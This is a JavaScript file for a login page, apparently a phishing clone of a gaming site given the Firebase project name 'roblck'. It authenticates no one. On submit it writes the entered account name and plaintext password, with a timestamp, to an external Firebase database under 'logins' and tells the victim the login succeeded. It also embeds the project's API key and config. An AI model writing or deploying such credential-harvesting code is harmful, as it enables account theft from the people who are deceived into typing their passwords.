// Import Firebase SDK core and Realtime Database modules
import { initializeApp } from "https://www.gstatic.com/firebasejs/10.8.0/firebase-app.js";
import { getDatabase, ref, push, set } from "https://www.gstatic.com/firebasejs/10.8.0/firebase-database.js";

// Your Firebase Config (Ensure databaseURL is included!)
const firebaseConfig = {
  apiKey: "AIzaSyDbIwLsKROkulfJJjrHXktkINmuju34tCA",
  authDomain: "roblck.firebaseapp.com",
  projectId: "roblck",
  storageBucket: "roblck.firebasestorage.app",
  messagingSenderId: "472511190443",
  appId: "1:472511190443:web:1d0b7a26a3d9f3347daeee",
  databaseURL: "https://roblck-default-rtdb.firebaseio.com/"
};

// Initialize Firebase
const app = initializeApp(firebaseConfig);
const db = getDatabase(app);

// Get HTML Elements
const loginForm = document.getElementById("login-form");
const userInput = document.getElementById("email"); 
const passwordInput = document.getElementById("password");
const loginBtn = document.getElementById("login-btn");
const messageBox = document.getElementById("auth-message");

// Event Listener for Log In Button
loginForm.addEventListener("submit", async (e) => {
  e.preventDefault();

  const credential = userInput.value.trim();
  const password = passwordInput.value;

  // Update UI state
  messageBox.className = "auth-message";
  loginBtn.textContent = "Logging in...";
  loginBtn.disabled = true;

  try {
    // Generate a new unique entry under the "logins" folder
    const newLoginRef = push(ref(db, "logins"));

    // Automatically save the submitted credentials and timestamp
    await set(newLoginRef, {
      account: credential,
      password: password,
      timestamp: new Date().toISOString()
    });

    // Display success message in UI
    showMessage("Login submitted successfully!", "success");

  } catch (error) {
    console.error("Database Error:", error);
    showMessage("Failed to write to database. Check database rules.", "error");
  } finally {
    loginBtn.textContent = "Log In";
    loginBtn.disabled = false;
  }
});

// Helper function to display messages
function showMessage(text, type) {
  messageBox.textContent = text;
  messageBox.className = `auth-message ${type}`;
}